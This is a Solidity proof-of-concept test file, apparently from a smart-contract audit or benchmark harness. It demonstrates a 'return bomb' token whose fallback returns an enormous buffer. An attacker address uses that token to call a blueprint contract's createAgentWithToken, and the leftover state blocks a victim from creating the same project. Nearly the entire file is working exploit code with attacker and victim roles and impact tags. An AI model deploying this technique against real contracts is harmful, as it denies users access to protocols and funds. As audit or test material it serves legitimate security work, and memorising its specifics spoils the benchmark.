// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract ReturnBombToken_9110_L11_r1 {
    fallback() external {
        assembly {
            return(0, 0x10000000)
        }
    }
}

contract Exploit_9110_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xB0B);
        address victim = address(0xCAFE);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        _enableToken(address(mockToken), 100e18);
        ReturnBombToken_9110_L11_r1 bomb = new ReturnBombToken_9110_L11_r1();
        _enableToken(address(bomb), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("victim-project");
        bool bombOk = _bombCall(attacker, pid, address(bomb));
        assertFalse(bombOk, "bomb call should revert");

        bool victimOk = _tryCreate(victim, pid, address(mockToken));
        assertFalse(victimOk, "victim should be blocked by persistent residue");
    }

    function _enableToken(address token, uint256 cost) private {
        blueprint.addPaymentAddress(token);
        blueprint.setCreateAgentTokenCost(token, cost);
    }

    function _bombCall(address attacker, bytes32 pid, address token) private returns (bool ok) {
        vm.prank(attacker);
        (ok,) = address(blueprint).call{gas: 2_000_000}(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                "proposal",
                address(0),
                "https://example.com",
                token
            )
        );
    }

    function _tryCreate(address who, bytes32 pid, address token) private returns (bool ok) {
        vm.prank(who);
        try blueprint.createAgentWithToken(pid, "proposal", address(0), "https://example.com", token) returns (bytes32) {
            ok = true;
        } catch {
            ok = false;
        }
    }
}
